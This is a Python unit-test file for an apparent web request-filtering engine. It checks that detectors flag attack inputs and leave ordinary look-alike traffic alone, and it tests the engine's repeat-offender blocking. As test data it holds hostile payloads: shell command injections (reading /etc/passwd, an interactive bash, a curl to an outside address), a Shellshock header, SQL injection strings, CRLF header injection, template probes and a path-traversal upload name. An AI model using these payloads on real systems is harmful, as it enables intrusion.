"""Detectors added after the Strix and Shannon study and the evasion review, with the traffic each must leave alone.

Each class pairs what a signal catches with ordinary requests that look close to it, because a check is only
useful if real users don't trip it.
"""
import json
import unittest
from urllib.parse import quote

from oluso.body import MAX_ITEMS, multipart_fields
from oluso.engine import Engine, object_ids
from oluso.policy import PolicyError, load_policy
from oluso.request import Request, clean_ip, network_key
from oluso.signals import request_signals
from oluso.store import MemoryStore
from tests.helpers import CHROME_159, chrome_headers, req, rulepack

RP = rulepack()
API = "api.example.com"
SAFARI_26 = ("Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) "
             "Version/26.0 Safari/605.1.15")
SAFARI_16_3 = SAFARI_26.replace("Version/26.0", "Version/16.3")
IPHONE_IN_APP = ("Mozilla/5.0 (iPhone; CPU iPhone OS 17_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) "
                 "Mobile/15E148 [FBAN/FBIOS;FBAV/440.0]")
ANDROID_PHONE = ("Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Mobile "
                 "Safari/537.36")
ANDROID_TABLET = ("Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 "
                  "Safari/537.36")


def keys(request, **kwargs):
    return {s.key for s in request_signals(request, RP, **kwargs)}


def query(value, **kwargs):
    return req("/api/v1/items/", host=API, query="id=" + quote(value), **kwargs)


def post(data, path="/api/v1/items/", content_type="application/json", **kwargs):
    body = data if isinstance(data, str) else json.dumps(data)
    return req(path, "POST", API, chrome_headers(**{"Content-Type": content_type}), body=body, **kwargs)


class CommandInjectionTests(unittest.TestCase):
    def test_shell_commands_after_a_separator(self):
        for value in ("1; ls -la", "x | whoami", "1 && cat /etc/passwd", "$(id)", "`whoami`", "127.0.0.1; sleep 5",
                      "a\nid", "x; curl http://203.0.113.5/a", "1 | bash -i", "f.txt; cat${IFS}/etc/passwd",
                      "x || uname -a", "x;ping -c 10 127.0.0.1"):
            with self.subTest(value=value):
                self.assertIn("command_injection", keys(query(value)))

    def test_ordinary_values(self):
        for value in ("Tom & Jerry", "P&ID", "P&ID drawings", "AT&T; cat food lovers", "Q&A | id card", "salt; pepper",
                      "id", "pwd", "a,b;c", "rock|pop|jazz", "price 5 | sleep well", "dogs; cats",
                      "Use `npm install` first"):
            with self.subTest(value=value):
                self.assertNotIn("command_injection", keys(query(value)))

    def test_long_free_text_isnt_judged(self):
        text = "Steps to reproduce. " * 20 + "Then run; cat /etc/hosts"
        self.assertNotIn("command_injection", keys(post({"comment": text})))


class CrlfTests(unittest.TestCase):
    def test_line_break_then_a_header(self):
        for q in ("next=%0d%0aSet-Cookie:%20a=1", "r=%0aLocation:%20http://x", "r=%250d%250aX-Test:1",
                  "r=%E5%98%8A%E5%98%8DSet-Cookie:a"):
            with self.subTest(q=q):
                self.assertIn("crlf_injection", keys(req("/", query=q)))

    def test_line_breaks_without_a_header(self):
        for q in ("note=line1%0aline2", "a=1%0d%0a", "t=x%0a%0ay"):
            with self.subTest(q=q):
                self.assertNotIn("crlf_injection", keys(req("/", query=q)))

    def test_body_text_isnt_judged(self):
        self.assertNotIn("crlf_injection", keys(post({"message": "Hi\r\nSubject: hello"})))


class ParameterFloodTests(unittest.TestCase):
    def test_parameter_mining(self):
        mined = "&".join(f"p{n}={1000 + n}" for n in range(250))
        self.assertIn("parameter_flood", keys(req("/api/v1/items/", host=API, query=mined)))
        self.assertIn("parameter_flood", keys(post({f"p{n}": n for n in range(101)})))

    def test_a_hundred_names_and_nested_keys(self):
        self.assertNotIn("parameter_flood", keys(req("/", query="&".join(f"p{n}=1" for n in range(100)))))
        rows = [{f"col{n}": n for n in range(30)} for _ in range(50)]
        self.assertNotIn("parameter_flood", keys(post({"rows": rows, "settings": {f"k{n}": 1 for n in range(150)}})))
        self.assertNotIn("parameter_flood", keys(req("/", query="a=1&" * 300)))


class MarkerTests(unittest.TestCase):
    def test_tool_markers(self):
        self.assertIn("injection_probe", keys(post({"html": "<h1 id=\"strix-nfkc\">"})))
        self.assertIn("injection_probe", keys(post({"__proto__": {"pollutionCanary": 1}})))
        self.assertIn("ua_attack_tool", keys(req(headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0) jwt_tool"})))
        boundary = chrome_headers(**{"Content-Type": "multipart/form-data; boundary=----shannonPhp2shellProbe"})
        self.assertIn("injection_probe", keys(req("/", "POST", headers=boundary)))
        self.assertIn("injection_probe", keys(req(headers=chrome_headers(**{"User-Agent": "() { :; }; /bin/id"}))))

    def test_template_probes_in_other_engines(self):
        for value in ("<%= 7*7 %>", "{{7*'7'}}", "@(6*6)", "{{config.items()}}"):
            with self.subTest(value=value):
                self.assertIn("injection_probe", keys(post({"name": value})))

    def test_full_width_markers(self):
        self.assertIn("injection_probe", keys(post({"name": "\uff1cscript\uff1e"})))

    def test_ordinary_html_and_operators(self):
        for value in ("<p class=\"lead\">Hello</p>", "<a href=\"/online\">Go online</a>", "dollars $in cash",
                      "{{ user.name }}", "2*3 = 6"):
            with self.subTest(value=value):
                self.assertNotIn("injection_probe", keys(post({"body": value})))


class HeaderValueTests(unittest.TestCase):
    def test_ordinary_headers_and_cookies(self):
        headers = chrome_headers(
            Cookie="_ga=GA1.1.1234567890.1700000000; sessionid=abc123; consent=%7B%22ads%22%3Afalse%7D",
            Referer="https://www.example.org/search?q=rock+and+roll&page=2",
            **{"If-None-Match": 'W/"5e-abc"', "X-Client-Port": "51234", "X-Webhook-Signature": "ab" * 64})
        self.assertFalse(keys(req(headers=headers)) & {"sql_injection", "injection_probe", "oob_callback",
                                                       "deserialization_probe"})

    def test_sql_in_a_user_agent_or_referer(self):
        for name, value in (("User-Agent", CHROME_159 + "' AND SLEEP(5)--"),
                            ("Referer", "https://a.example/?id=1 UNION SELECT NULL,NULL--")):
            with self.subTest(name=name):
                self.assertIn("sql_injection", keys(req(headers=chrome_headers(**{name: value}))))


class FetchMetadataTests(unittest.TestCase):
    def test_safari_versions_and_web_views(self):
        self.assertIn("no_fetch_metadata", keys(req(headers={"User-Agent": SAFARI_26, "Accept-Language": "en"})))
        for ua in (SAFARI_16_3, IPHONE_IN_APP):
            with self.subTest(ua=ua):
                self.assertNotIn("no_fetch_metadata", keys(req(headers={"User-Agent": ua, "Accept-Language": "en"})))
        self.assertNotIn("no_fetch_metadata", keys(req(headers={
            "User-Agent": SAFARI_26, "Accept-Language": "en", "Sec-Fetch-Site": "none", "Sec-Fetch-Mode": "navigate",
            "Sec-Fetch-Dest": "document"})))

    def test_plain_http_skips_fetch_metadata(self):
        bare = {"User-Agent": CHROME_159, "Accept-Language": "en"}
        self.assertIn("no_fetch_metadata", keys(req(headers=bare, scheme="https")))
        self.assertNotIn("no_fetch_metadata", keys(req(headers=bare, scheme="http")))

    def test_same_origin_with_matching_origin(self):
        for origin, extra in (("https://api.example.com", {}), ("https://api.example.com:8443", {}),
                              ("https://public.example.com", {"X-Forwarded-Host": "public.example.com"}),
                              ("null", {})):
            with self.subTest(origin=origin):
                headers = chrome_headers(Origin=origin, **extra)
                self.assertNotIn("fetch_metadata_mismatch", keys(req(host=API, headers=headers)))
        cross = chrome_headers(Origin="https://app.example.com", **{"Sec-Fetch-Site": "same-site"})
        self.assertNotIn("fetch_metadata_mismatch", keys(req(host=API, headers=cross)))


class ClientHintTests(unittest.TestCase):
    def test_mobile_hint_on_phones_tablets_and_desktops(self):
        phone = chrome_headers(ANDROID_PHONE, platform='"Android"', **{"Sec-Ch-Ua-Mobile": "?1"})
        tablet = chrome_headers(ANDROID_TABLET, platform='"Android"')  # Sec-Ch-Ua-Mobile: ?0
        for headers in (phone, tablet, chrome_headers()):
            with self.subTest(ua=headers["User-Agent"]):
                self.assertNotIn("client_hints_mismatch", keys(req(headers=headers)))
        desktop_says_mobile = chrome_headers(**{"Sec-Ch-Ua-Mobile": "?1"})
        self.assertIn("client_hints_mismatch", keys(req(headers=desktop_says_mobile)))

    def test_missing_hints_only_on_desktop_chrome(self):
        for ua in (ANDROID_PHONE, "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:150.0) Gecko/20100101 Firefox/150.0",
                   SAFARI_26):
            with self.subTest(ua=ua):
                headers = {k: v for k, v in chrome_headers(ua).items() if not k.startswith("Sec-Ch-Ua")}
                self.assertNotIn("client_hints_missing", keys(req(headers=headers, scheme="https")))

    def test_cors_preflight_carries_no_hints(self):
        # Seen in real logs: Chrome sends the Sec-Fetch headers, Origin, and Accept-Language on a preflight, but no
        # client hints.
        sent = chrome_headers(**{"Sec-Fetch-Site": "cross-site", "Origin": "https://app.example.org",
                                 "Access-Control-Request-Method": "POST"})
        preflight = {k: v for k, v in sent.items() if not k.startswith("Sec-Ch-Ua")}
        self.assertNotIn("client_hints_missing", keys(req(method="OPTIONS", headers=preflight, scheme="https")))
        self.assertIn("client_hints_missing", keys(req(method="POST", headers=preflight, scheme="https")))


class UrlSchemeTests(unittest.TestCase):
    def test_app_schemes_and_ordinary_text(self):
        for value in ("myapp://oauth2redirect", "com.example.app://callback?code=1", "note:/path", "c:\\temp\\x",
                      "see https://www.example.org/docs"):
            with self.subTest(value=value):
                self.assertFalse(keys(post({"redirect_uri": value})) & {"single_label_url", "internal_url",
                                                                         "ip_literal_url"})

    def test_internal_hosts_under_any_scheme(self):
        for value in ("myapp://127.0.0.1/", "redis://10.0.0.5:6379/0", "HTTPS:\\\\169.254.169.254\\latest"):
            with self.subTest(value=value):
                self.assertIn("internal_url", keys(post({"url": value})))

    def test_scheme_less_url_only_as_a_whole_value(self):
        self.assertNotIn("internal_url", keys(post({"path": "docs//10.0.0.5/notes"})))


class CrashTests(unittest.TestCase):
    def test_huge_version_numbers_dont_raise(self):
        huge = "1" * 4400
        for headers in (chrome_headers(**{"Sec-Ch-Ua": f'"Chromium";v="{huge}"'}),
                        chrome_headers(CHROME_159.replace("159.0.0.0", huge + ".0.0.0")),
                        {"User-Agent": f"Mozilla/5.0 (X11; Linux x86_64; rv:{huge}) Gecko/20100101 Firefox/{huge}"}):
            with self.subTest(ua=headers["User-Agent"][:40]):
                with self.assertNoLogs("oluso", "ERROR"):
                    self.assertNotIn("check_error", keys(req(headers=headers)))


class UnreadInputTests(unittest.TestCase):
    def test_body_the_adapter_didnt_pass_on(self):
        self.assertIn("unread_input", keys(req("/", "POST", body="", body_complete=False)))

    def test_more_values_than_oluso_reads(self):
        self.assertIn("unread_input", keys(post({"ids": list(range(MAX_ITEMS + 10))})))
        self.assertNotIn("unread_input", keys(post({"ids": list(range(500))})))

    def test_json_nested_past_the_caps(self):
        for body in ("[" * 40 + "]" * 40, "[" * 60000):  # past MAX_DEPTH, and past what json itself accepts
            with self.subTest(depth=body.count("[")):
                found = keys(post(body))
                self.assertIn("unread_input", found)
                self.assertNotIn("check_error", found)
        self.assertNotIn("unread_input", keys(post("[" * 20 + "]" * 20)))

    def test_json_past_512_levels_reads_the_same_on_every_python(self):
        def reason(body):
            return [s.reason for s in request_signals(post(body), RP) if s.key == "unread_input"]
        deep = ["JSON nested deeper than a parser accepts"]
        for body in ("[" * 513 + "]" * 513, "[" * 600, '{"a":' * 513 + "1" + "}" * 513):
            with self.subTest(depth=body.count("[") + body.count("{")):
                self.assertEqual(reason(body), deep)
        self.assertEqual(reason("[" * 512 + "]" * 512), ["more fields or nesting than Oluso reads"])
        self.assertEqual(reason('["a' + "[" * 600 + '"]'), [])  # brackets inside a string nest nothing


class BodyTests(unittest.TestCase):
    def test_multipart_file_parts_give_their_names(self):
        body = ('--b\r\nContent-Disposition: form-data; name="a"\r\n\r\n1\r\n'
                '--b\r\nContent-Disposition: form-data; name="f"; filename="../../x.php"\r\n'
                'Content-Type: application/octet-stream\r\n\r\n<?php ?>\r\n--b--\r\n')
        self.assertEqual(multipart_fields(body, "multipart/form-data; boundary=b"),
                         [("a", "1", False), ("f", "../../x.php", True)])
        found = keys(post(body, content_type="multipart/form-data; boundary=b"))
        self.assertIn("injection_probe", found)  # ../../ in the file name

    def test_json_body_with_a_form_content_type_is_read_both_ways(self):
        found = keys(post('{"__proto__": {"a": 1}}', content_type="application/x-www-form-urlencoded"))
        self.assertIn("prototype_pollution", found)


class RequestTests(unittest.TestCase):
    def test_addresses(self):
        self.assertEqual(clean_ip(" ::ffff:203.0.113.5 "), "203.0.113.5")
        self.assertEqual(clean_ip("2a00:1:2:3::1"), "2a00:1:2:3::1")
        self.assertEqual(network_key("2a00:1:2:3:aaaa::1"), "2a00:1:2:3::/64")
        self.assertEqual(network_key("203.0.113.5"), "203.0.113.5")
        self.assertEqual(network_key(""), "")

    def test_cookies_and_overrides(self):
        r = Request.build("GET", "API.example.com.:443", "/", {"Cookie": "s=1; t=2; s=3",
                                                                "X-HTTP-Method-Override": "delete"})
        self.assertEqual(r.host, "api.example.com")
        self.assertEqual(r.cookie("s"), "3")
        self.assertEqual(r.cookies("s"), [("s", "1"), ("s", "3")])
        self.assertEqual(r.method_override, "DELETE")


class ObjectIdTests(unittest.TestCase):
    def test_lists_suffixes_and_bodies(self):
        self.assertEqual(object_ids(req("/api/orders/5.json")), ["5"])
        self.assertEqual(object_ids(req("/api/orders/", query="id=1,2,2")), ["1", "2"])
        self.assertEqual(object_ids(req("/api/orgs/7/orders/", query="id=1,2")), ["7/1", "7/2"])
        body = json.dumps({"query": "q", "variables": {"orderId": "9"}})
        self.assertEqual(object_ids(req("/graphql", "POST", body=body)), ["9"])
        self.assertEqual(object_ids(req("/api/v1.2/report.pdf")), [])


class ProbeLimitTests(unittest.TestCase):
    POLICY = {"version": "p", "mode": "enforce", "session_keys": ["sessionid"],
              "routes": [{"name": "hook", "path_prefix": "/hook/", "kind": "machine"}]}

    def setUp(self):
        self.now = 1_800_000_000.0
        self.engine = Engine(load_policy(self.POLICY), RP, clock=lambda: self.now)

    def send(self, request):
        decision = self.engine.decide(request)
        self.engine.record_outcome(request, decision, 403 if decision.blocked else 200)
        return decision

    def test_three_stopped_probes_flag_the_sender(self):
        for value in ("1 OR 1=1", "1 UNION SELECT 1,2", "1 AND SLEEP(5)"):
            self.assertEqual(self.send(query(value, ip="198.51.100.7")).verdict, "block")
        clean = self.send(req("/api/v1/items/", host=API, ip="198.51.100.7"))
        self.assertEqual(clean.verdict, "block")
        self.assertIn("flagged_actor", [s.key for s in clean.signals])
        self.assertEqual(self.send(req("/api/v1/items/", host=API, ip="198.51.100.8")).verdict, "allow")

    def test_the_session_is_flagged_too(self):
        cookie = chrome_headers(Cookie="sessionid=s1")
        for n, value in enumerate(("1 OR 1=1", "1 UNION SELECT 1,2", "1 AND SLEEP(5)")):
            self.send(query(value, ip=f"198.51.100.{n + 1}", headers=cookie))
        self.assertEqual(self.send(req("/", host=API, ip="198.51.100.50", headers=cookie)).verdict, "block")

    def test_ipv6_senders_count_by_network(self):
        for n, value in enumerate(("1 OR 1=1", "1 UNION SELECT 1,2", "1 AND SLEEP(5)")):
            self.send(query(value, ip=f"2a00:1:2:3::{n + 1:x}"))
        self.assertEqual(self.send(req("/", host=API, ip="2a00:1:2:3::99")).verdict, "block")

    def test_a_flag_people_can_pass_doesnt_turn_allowed_saves_into_probes(self):
        # Many sign-ins from an office leave a challenge on its address. An editor there solves it, and each save of a
        # post with a script in it is allowed, so the saves mustn't add up to a block. A flag nobody can pass still
        # makes them count, and an attack counts under either flag.
        editor = chrome_headers(Cookie="sessionid=ed", **{"Content-Type": "application/json"})
        for passable, body, last in ((True, '{"a": "<script"}', "challenge"), (False, '{"a": "<script"}', "block"),
                                     (True, '{"a": "1 OR 1=1"}', "block")):
            with self.subTest(passable=passable, body=body):
                self.engine = Engine(load_policy(dict(self.POLICY, address_flag_verdict="challenge", actions={
                    "default": {"weights": {"injection_probe": 20}},
                    "busy": {"limits": [{"name": "crowd", "by": "ip", "max": 1, "window": 60, "verdict": "challenge",
                                         "flag_ttl": 3600, "passable": passable}]}})), RP, clock=lambda: self.now,
                    challenge_secret=b"0123456789abcdef")
                for _ in range(2):
                    self.engine.decide(req("/", host=API, ip="198.51.100.9"), action="busy")
                saves = [self.send(req("/posts/7", "POST", API, editor, body=body, ip="198.51.100.9"))
                         for _ in range(5)]
                self.assertEqual(saves[0].verdict, "challenge" if "script" in body else "block")
                self.assertEqual("probe-limit" in saves[2].limits, last == "block")
                clean = self.send(req("/", host=API, ip="198.51.100.9", headers=editor))
                self.assertEqual((clean.verdict, clean.passable), (last, last == "challenge"))

    def test_weak_signals_and_machine_routes_dont_count(self):
        for _ in range(5):  # injection_probe alone scores 50, under the challenge line, so it's allowed
            self.assertEqual(self.send(post({"a": "<script"}, ip="198.51.100.9")).verdict, "allow")
        self.assertEqual(self.send(req("/", host=API, ip="198.51.100.9")).verdict, "allow")
        hook = {"User-Agent": "gateway/1.0", "Content-Type": "application/json"}
        for _ in range(5):
            self.send(req("/hook/", "POST", API, hook, body='{"q": "1 OR 1=1"}', ip="192.0.2.10"))
        self.assertEqual(self.send(req("/hook/", "POST", API, hook, body="{}", ip="192.0.2.10")).verdict, "allow")

    def url_probe(self, n, ip="198.51.100.9", **kwargs):
        # A template test string scores 50 alone; a script tag in the URL scores enough to be challenged by itself.
        return self.send(req("/search/", host=API, query=f"q=%7B%7B7*7%7D%7D{n}", ip=ip, **kwargs))

    def test_test_strings_in_urls_add_up(self):
        for n in range(9):  # each scores 50, under the challenge line, so each is allowed
            self.assertEqual(self.url_probe(n).verdict, "allow")
        tenth = self.url_probe(9)
        self.assertEqual(tenth.verdict, "allow")
        self.assertIn("probe-limit", tenth.limits)
        clean = self.send(req("/", host=API, ip="198.51.100.9"))
        self.assertEqual(clean.verdict, "block")
        self.assertIn("flagged_actor", [s.key for s in clean.signals])
        self.assertEqual(self.send(req("/", host=API, ip="198.51.100.10")).verdict, "allow")

    def test_url_probes_flag_the_session_too(self):
        cookie = chrome_headers(Cookie="sessionid=s9")
        for n in range(10):
            self.url_probe(n, ip=f"198.51.100.{n + 20}", headers=cookie)
        self.assertEqual(self.send(req("/", host=API, ip="198.51.100.60", headers=cookie)).verdict, "block")

    def test_bodies_and_the_window_dont_add_up(self):
        for _ in range(12):  # an editor saving a page that holds HTML
            self.assertEqual(self.send(post({"a": "<script"}, ip="198.51.100.11")).verdict, "allow")
        self.assertEqual(self.send(req("/", host=API, ip="198.51.100.11")).verdict, "allow")
        for n in range(9):
            self.url_probe(n, ip="198.51.100.12")
        self.now += 3601
        self.url_probe(9, ip="198.51.100.12")
        self.assertEqual(self.send(req("/", host=API, ip="198.51.100.12")).verdict, "allow")

    def test_url_probe_limit_setting(self):
        engine = Engine(load_policy(dict(self.POLICY, url_probe_limit=0)), RP, clock=lambda: self.now)
        for n in range(20):
            engine.decide(req("/search/", host=API, query=f"q=%7B%7B7*7%7D%7D{n}", ip="198.51.100.13"))
        self.assertEqual(engine.decide(req("/", host=API, ip="198.51.100.13")).verdict, "allow")
        engine = Engine(load_policy(dict(self.POLICY, url_probe_limit=2)), RP, clock=lambda: self.now)
        for n in range(2):
            engine.decide(req("/search/", host=API, query=f"q=%7B%7B7*7%7D%7D{n}", ip="198.51.100.14"))
        self.assertEqual(engine.decide(req("/", host=API, ip="198.51.100.14")).verdict, "block")
        self.assertEqual(load_policy(self.POLICY).url_probe_limit, 10)

    def test_window_and_off_switch(self):
        for value in ("1 OR 1=1", "1 UNION SELECT 1,2"):
            self.send(query(value, ip="198.51.100.7"))
        self.now += 3601
        self.send(query("1 AND SLEEP(5)", ip="198.51.100.7"))
        self.assertEqual(self.send(req("/", host=API, ip="198.51.100.7")).verdict, "allow")
        engine = Engine(load_policy(dict(self.POLICY, probe_limit=0)), RP, clock=lambda: self.now)
        for value in ("1 OR 1=1", "1 UNION SELECT 1,2", "1 AND SLEEP(5)"):
            engine.decide(query(value, ip="198.51.100.7"))
        self.assertEqual(engine.decide(req("/", host=API, ip="198.51.100.7")).verdict, "allow")

    def test_policy_values_are_checked(self):
        for bad in ({"probe_limit": -1}, {"probe_limit": "3"}, {"probe_window": 0}, {"url_probe_limit": -1},
                    {"url_probe_limit": 2.5}):
            with self.subTest(bad=bad):
                with self.assertRaises(PolicyError):
                    load_policy(dict(self.POLICY, **bad))


class RepeatFlagTests(unittest.TestCase):
    """An address that comes back after its flag runs out is flagged for longer each time (repeat_flags)."""
    POLICY = {"version": "p", "mode": "enforce"}
    IP = "198.51.100.7"
    HOUR = 3600

    def setUp(self):
        self.now = 1_800_000_000.0
        self.engine = self.make()

    def make(self, **extra):
        return Engine(load_policy(dict(self.POLICY, **extra)), RP, clock=lambda: self.now,
                      challenge_secret=b"0123456789abcdef")

    def probe(self, engine=None):
        engine = engine or self.engine
        for value in ("1 OR 1=1", "1 UNION SELECT 1,2", "1 AND SLEEP(5)"):
            engine.decide(query(value, ip=self.IP))

    def clean(self, engine=None):
        return (engine or self.engine).decide(req("/", host=API, ip=self.IP)).verdict

    def test_a_flag_that_comes_back_lasts_four_times_longer(self):
        self.probe()
        self.now += self.HOUR + 1
        self.assertEqual(self.clean(), "allow")  # the first flag lasts probe_flag_ttl, as before
        self.probe()
        self.now += 4 * self.HOUR - 60
        self.assertEqual(self.clean(), "block")
        self.now += 61
        self.assertEqual(self.clean(), "allow")
        self.probe()
        self.now += 16 * self.HOUR - 60
        self.assertEqual(self.clean(), "block")
        self.now += 61
        self.assertEqual(self.clean(), "allow")

    def test_probes_while_flagged_are_the_same_strike(self):
        self.probe()
        self.now += 600
        self.probe()  # renews the flag for an hour from now, at the same length
        self.now += self.HOUR + 1
        self.assertEqual(self.clean(), "allow")

    def left(self, engine=None):
        """Seconds until the address's front page opens again, to 10 minutes, and what stops it until then."""
        engine, start, stops = engine or self.engine, self.now, []
        while (d := engine.decide(req("/", host=API, ip=self.IP))).verdict != "allow":
            stops += [(d.verdict, d.passable)] * ((d.verdict, d.passable) not in stops)
            self.now += 600
            self.assertLess(self.now - start, 3 * 86400)
        return self.now - start, stops

    def probe_for(self, seconds, engine=None):
        for _ in range(0, seconds, 900):
            self.probe(engine)
            self.now += 900
        self.now -= 900

    def test_probes_that_outlast_their_flag_lengthen_it(self):
        # A sender that never lets up mustn't do better than one that waits the flag out and starts again.
        self.probe_for(75 * 60)
        self.assertEqual(self.left(), (4 * self.HOUR, [("block", False)]))

    def test_each_step_waits_for_the_length_the_last_one_gave(self):
        # 1 hour, then 4 more, then 16 more, and no longer than max_ttl after that.
        for hours, lasts in ((4, 4), (6, 16), (22, 24), (30, 24)):
            with self.subTest(hours=hours):
                self.setUp()
                self.probe_for(hours * self.HOUR)
                self.assertEqual(self.left()[0], lasts * self.HOUR)

    def trip_for(self, engine, action, seconds, every=100):
        for _ in range(0, seconds, every):
            engine.decide(req("/", host=API, ip=self.IP), action=action)
            self.now += every
        self.now -= every

    def limited(self, mode="enforce", **limits):
        """An engine with a challenge that trips on the second request in two minutes, for each action named."""
        base = {"by": "ip", "max": 1, "window": 120, "verdict": "challenge", "flag_ttl": self.HOUR}
        return self.make(mode=mode, actions={
            name: {"limits": [{**base, "name": name, **limit}]} for name, limit in limits.items()})

    def test_a_passable_limit_lengthens_its_flag_by_one_step_however_long_it_trips(self):
        # An office or a carrier can stay over one all day. A script that guesses passwords looks the same.
        for flag_ttl, seconds in ((self.HOUR, 65 * 60), (self.HOUR, 8 * self.HOUR), (self.HOUR, 30 * self.HOUR),
                                  (300, 1800), (600, 2700)):
            with self.subTest(flag_ttl=flag_ttl, seconds=seconds):
                engine = self.limited(crowd={"passable": True, "flag_ttl": flag_ttl})
                self.trip_for(engine, "crowd", seconds)
                self.assertEqual(self.left(engine), (4 * flag_ttl, [("challenge", True)]))

    def test_a_passable_limit_that_outlasts_its_flag_adds_nothing_to_the_next_one(self):
        engine = self.limited(crowd={"passable": True}, other={"passable": True})
        self.trip_for(engine, "crowd", 8 * self.HOUR)
        self.left(engine)
        self.trip_for(engine, "other", 200)  # the second strike within a day, as if the crowd had left at once
        self.assertEqual(self.left(engine)[0], 4 * self.HOUR)

    def test_a_firm_limit_that_outlasts_its_flag_keeps_its_length(self):
        # A carrier's customers can keep one tripped all day too, and nobody there could pass a longer flag.
        engine = self.limited(scan={})
        self.trip_for(engine, "scan", 8 * self.HOUR)
        self.assertEqual(self.left(engine), (self.HOUR, [("challenge", False)]))

    def test_a_short_firm_flag_doesnt_end_a_long_passable_one(self):
        engine = self.limited(crowd={"passable": True}, scan={"flag_ttl": 600})
        self.trip_for(engine, "crowd", 2 * self.HOUR)
        self.trip_for(engine, "scan", 200)
        start = self.now
        self.assertFalse(engine.decide(req("/", host=API, ip=self.IP)).passable)
        self.now += 601
        self.assertTrue(engine.decide(req("/", host=API, ip=self.IP)).passable)
        self.left(engine)
        self.assertGreater(self.now - start, 3.9 * self.HOUR)

    def test_what_one_burst_left_in_the_window_doesnt_lengthen_its_flag(self):
        # A burst of 11, then one ordinary request every 400 seconds. The burst stays in the limit's window for an hour
        # and keeps it tripped for longer than its flag, but it's still the same burst.
        engine = self.make(global_limits=[
            {"name": "burst", "by": "ip", "max": 10, "window": self.HOUR, "verdict": "challenge", "passable": True,
             "flag_ttl": 600}])
        for _ in range(11):
            self.clean(engine)
        for _ in range(8):
            self.now += 400
            self.assertEqual(self.clean(engine), "challenge")
        self.now += 601
        self.assertEqual(self.clean(engine), "allow")

    def test_what_one_run_of_probes_left_in_the_window_doesnt_lengthen_its_flag(self):
        # Three probes, then one every 500 seconds. Each trips the limit again, but only with the first three's help.
        engine = self.make(probe_window=self.HOUR, probe_flag_ttl=600)
        self.probe(engine)
        for _ in range(6):
            self.now += 500
            engine.decide(query("1 OR 1=1", ip=self.IP))
        self.now += 601
        self.assertEqual(self.clean(engine), "allow")

    def test_an_older_engine_on_the_same_store_still_reads_the_strikes(self):
        # Engines from before the rest was kept take the record's last word as the strikes. A time there would read as
        # a billion of them and flag the address for a day.
        self.probe_for(75 * 60)
        self.left()
        self.probe()
        record = self.engine.store.flag_reason(self.engine._strikes_key("*", self.IP), self.now)
        self.assertEqual(record, f"allow|since {int(self.now)} outlasted 1 strikes 2")

    def test_strikes_an_older_engine_wrote_still_count(self):
        # Its record holds no times. The next flag goes on from its strikes, and nothing counts as having outlasted one.
        key = self.engine._strikes_key("*", self.IP)
        self.engine.store.flag(key, 86400, "allow|strikes 2", self.now)
        self.now += 5 * self.HOUR
        self.probe()
        self.assertEqual(self.engine.store.flag_reason(key, self.now),
                         f"allow|since {int(self.now)} outlasted 0 strikes 3")
        self.assertEqual(self.left()[0], 16 * self.HOUR)
        # The same while its flag is still on: the attack renews that flag at the length it has.
        engine = self.make()
        engine.store.flag(key, 86400, "allow|strikes 2", self.now)
        engine.store.flag(engine._ip_flag("*", self.IP), 4 * self.HOUR, "block|probe-limit", self.now)
        self.now += 2 * self.HOUR
        self.probe(engine)
        self.assertEqual(engine.store.flag_reason(key, self.now), "allow|strikes 2")
        self.assertEqual(self.left(engine)[0], 4 * self.HOUR)
        for junk in ("allow|strikes", "allow|strikes x", "allow|since 5 strikes 2", "block|strikes 2"):
            with self.subTest(junk=junk):
                engine = self.make()
                engine.store.flag(key, 86400, junk, self.now)
                self.probe(engine)
                self.assertEqual(self.left(engine)[0], self.HOUR)

    def test_a_sender_that_waits_out_a_day_starts_over_unless_the_window_is_longer(self):
        for window, last in ((86400, [1, 4]), (2 * 86400, [24, 24])):
            with self.subTest(window=window):
                engine, hours = self.make(repeat_flags={"window": window}), []
                for _ in range(6):
                    self.probe(engine)
                    hours.append(self.left(engine)[0] // self.HOUR)
                self.assertEqual(hours, [1, 4, 16, 24] + last)

    def test_a_flag_with_no_strike_on_record_doesnt_count_as_time_over_a_limit(self):
        # An error probe flags the address without a strike. The first trip after that is the first strike, not one that
        # outlasted a flag.
        engine = self.limited(mode="shadow", crowd={"passable": True})
        r = query("5'", ip=self.IP)
        engine.record_outcome(r, engine.decide(r), 500)
        self.now += 1800
        self.assertEqual(self.clean(engine), "block")
        self.trip_for(engine, "crowd", 200)
        self.assertEqual(self.left(engine)[0], self.HOUR)

    def test_a_quiet_window_starts_over(self):
        self.probe()
        self.now += 86400 + self.HOUR
        self.probe()
        self.now += self.HOUR + 1
        self.assertEqual(self.clean(), "allow")

    def test_the_cap_and_the_off_switch(self):
        capped = self.make(repeat_flags={"max_ttl": 2 * self.HOUR})
        self.probe(capped)
        self.now += self.HOUR + 1
        self.probe(capped)
        self.now += 2 * self.HOUR + 1
        self.assertEqual(self.clean(capped), "allow")
        off = self.make(repeat_flags={"factor": 1})
        self.probe(off)
        self.now += self.HOUR + 1
        self.probe(off)
        self.now += self.HOUR + 1
        self.assertEqual(self.clean(off), "allow")

    def test_a_flag_longer_than_the_cap_keeps_its_length(self):
        engine = self.make(probe_flag_ttl=3 * self.HOUR, repeat_flags={"max_ttl": 2 * self.HOUR})
        self.probe(engine)
        self.now += 3 * self.HOUR - 60
        self.assertEqual(self.clean(engine), "block")

    def test_policy_values_are_checked(self):
        self.assertEqual(load_policy(self.POLICY).repeat_flags.factor, 4)
        for bad in ([], {"factor": 0}, {"factor": 2.5}, {"window": 0}, {"max_ttl": -1}, {"max_ttl": 8 * 86400},
                    {"factor": 4, "other": 1}):
            with self.subTest(bad=bad):
                with self.assertRaises(PolicyError):
                    load_policy(dict(self.POLICY, repeat_flags=bad))


class ScriptInjectionTests(unittest.TestCase):
    """A script in the URL is challenged on its own. In 2018's public lab capture, ten reflected <script> payloads a
    day got through before the probe limit counted them, because each scored only injection_probe's 50. The URL check
    takes injection_probe's place, so the two don't add up to a block."""

    def decide(self, request):
        from oluso import templates
        engine = Engine(load_policy(templates.template("basic")), RP, store=MemoryStore(), clock=lambda: 1000.0)
        return engine.decide(request)

